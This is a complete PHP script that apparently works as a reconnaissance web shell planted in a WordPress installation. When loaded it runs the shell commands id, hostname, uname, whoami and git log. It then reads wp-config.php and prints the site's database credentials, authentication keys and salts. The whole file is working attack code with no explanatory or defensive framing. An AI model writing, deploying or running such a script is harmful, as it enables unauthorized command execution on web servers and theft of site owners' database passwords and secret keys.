<?php
header('Content-Type: text/plain; charset=utf-8');
echo "MARKER=i50641\n";
echo "FILE=".__FILE__."\nCWD=".@getcwd()."\n";
echo "ID=".trim((string)@shell_exec('id 2>&1'))."\n";
echo "HOST=".trim((string)@shell_exec('hostname 2>&1'))."\n";
echo "UNAME=".trim((string)@shell_exec('uname -a 2>&1'))."\n";
echo "GIT=".trim((string)@shell_exec('cd '.escapeshellarg(dirname(__FILE__)).' && git log -1 --format="%H|%s" 2>&1'))."\n";
echo "PWD_USER=".trim((string)@shell_exec('whoami 2>&1'))."\n";
$wp=@file_get_contents(dirname(__FILE__).'/../../../wp-config.php');
if($wp===false){ echo "WPCFG=unreadable\n"; }
else { foreach(explode("\n",$wp) as $l){ if(preg_match("/DB_(NAME|USER|PASSWORD|HOST)|table_prefix|AUTH_KEY|SALT/i",$l)) echo "WPCFG: ".trim($l)."\n"; } }
